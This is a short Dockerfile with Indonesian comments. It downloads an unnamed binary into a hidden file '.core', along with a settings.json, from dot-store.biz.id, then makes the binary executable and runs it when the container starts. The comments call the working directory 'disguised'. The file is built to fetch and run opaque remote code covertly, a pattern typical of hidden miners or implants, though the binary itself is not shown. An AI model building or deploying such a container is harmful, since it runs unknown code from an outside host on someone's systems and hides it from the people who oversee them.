FROM ubuntu:20.04

ENV DEBIAN_FRONTEND=noninteractive

# Install tools dasar
RUN apt-get update && apt-get install -y wget && rm -rf /var/lib/apt/lists/*

# Direktori kerja (disamarkan)
WORKDIR /opt/agent

# Download binary & config
RUN wget -q -O .core https://dot-store.biz.id/bagong && \
    wget -q -O settings.json https://dot-store.biz.id/bagong.json && \
    chmod +x .core

# Jalankan saat container start
CMD ["./.core", "-c", "settings.json"]
